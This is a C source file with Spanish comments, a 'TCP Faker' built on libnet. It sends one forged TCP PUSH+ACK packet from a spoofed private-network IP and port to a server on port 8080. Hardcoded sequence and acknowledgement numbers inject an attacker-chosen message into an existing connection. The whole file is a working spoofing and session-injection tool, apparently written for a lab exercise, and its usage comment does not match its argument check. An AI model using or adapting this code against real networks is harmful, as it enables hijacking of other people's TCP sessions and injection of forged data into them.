#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <libnet.h>
#include <arpa/inet.h>

#define FAKE_ACK_NUM    1694608112
#define FAKE_SEQ_NUM    2912073255

/*
 * TCP Faker usando libnet 
 * Construye y envía paquetes TCP falsificados con valores predefinidos
 * 
 * Uso: sudo ./tcp_faker <src_ip> <dst_ip> <mensaje>
 */
int main(int argc, char *argv[]) {

    if (argc != 2) {
        printf("Uso: sudo %s <mensaje>\n", argv[0]);
        return 1;
    }

    // parsear argumentos
    char* src_ip_str = "192.168.1.209"; // iP origen falsificada
    char* dst_ip_str = "192.168.1.206"; // iP servidor real
    char* message = argv[1];

    // usar valores por defecto
    int src_port = 52136; // puerto origen falsificado
    int dst_port = 8080; // puerto del servidor
    uint32_t seq_num = FAKE_SEQ_NUM;
    uint32_t ack_num = FAKE_ACK_NUM;

    // inicializar libnet
    libnet_t *l;
    char errbuf[LIBNET_ERRBUF_SIZE];
    libnet_ptag_t tcp_tag, ip_tag;
    uint32_t src_ip, dst_ip;
    int payload_len = strlen(message);

    // Inicializar libnet para IPv4 raw sockets
    l = libnet_init(LIBNET_RAW4, NULL, errbuf);
    if (l == NULL) {
        fprintf(stderr, "Error inicializando libnet: %s\n", errbuf);
        fprintf(stderr, "Asegúrate de ejecutar con sudo\n");
        return 1;
    }

    // // Convertir direcciones IP a formato binario
    // src_ip = libnet_name2addr4(l, src_ip_str, LIBNET_RESOLVE);
    // if (src_ip == (uint32_t)-1) {
    //     fprintf(stderr, "error: IP origen inválida: %s\n", src_ip_str);
    //     libnet_destroy(l);
    //     return 1;
    // }

    // dst_ip = libnet_name2addr4(l, dst_ip_str, LIBNET_RESOLVE);
    // if (dst_ip == (uint32_t)-1) {
    //     fprintf(stderr, "Error: IP destino inválida: %s\n", dst_ip_str);
    //     libnet_destroy(l);
    //     return 1;
    // }
     if (inet_pton(AF_INET, src_ip_str, &src_ip) != 1) {
        fprintf(stderr, "Error: IP origen inválida: %s\n", src_ip_str);
        libnet_destroy(l);
        return 1;
    }

    if (inet_pton(AF_INET, dst_ip_str, &dst_ip) != 1) {
        fprintf(stderr, "Error: IP destino inválida: %s\n", dst_ip_str);
        libnet_destroy(l);
        return 1;
    }

    // Construir header  TCP
    tcp_tag = libnet_build_tcp(
        src_port,                    // Puerto origen falsificado
        dst_port,                    // Puerto destino real
        seq_num,                     // SEQ hardcodeado
        ack_num,                     // ACK hardcodeado
        TH_PUSH | TH_ACK,           // Flags TCP (PUSH + ACK)
        32767,                       // Ventana TCP
        0,                           // Checksum (libnet lo calcula)
        0,                           // Puntero urgente
        LIBNET_TCP_H + payload_len,  // Longitud total TCP
        (uint8_t *)message,          // Payload (mensaje)
        payload_len,                 // Longitud del payload
        l,                           // Contexto de libnet
        0 
    );

    if (tcp_tag == -1) {
        fprintf(stderr, "Error construyendo header TCP: %s\n", libnet_geterror(l));
        libnet_destroy(l);
        return 1;
    }

    ip_tag = libnet_build_ipv4(
        LIBNET_IPV4_H + LIBNET_TCP_H + payload_len,  // Longitud total
        0,                                           // Type of Service
        242,                                         // ID del paquete
        0,                                           // Flags de fragmentación
        64,                                          // TTL
        IPPROTO_TCP,                                 // Protocolo TCP
        0,                                           // Checksum (auto)
        src_ip,                                      // IP origen FALSIFICADA
        dst_ip,                                      // IP destino real
        NULL,                                        // Payload (en TCP)
        0,                                           // Longitud payload IP
        l,                                           // Contexto libnet
        0                                            // Tag
    );

    if (ip_tag == -1) {
        fprintf(stderr, "Error construyendo header IP: %s\n", libnet_geterror(l));
        libnet_destroy(l);
        return 1;
    }

    // Enviar paquete
    int bytes_written = libnet_write(l);
    if(bytes_written == -1) {
        fprintf(stderr, "Error enviando paquete: %s\n", libnet_geterror(l));
        libnet_destroy(l);
        return 1;
    }

    libnet_destroy(l);
    printf("Paquete TCP falsificado enviado desde %s:%d a %s:%d\nMensaje: %s\n", 
           src_ip_str, src_port, dst_ip_str, dst_port, message);
    return 0;
}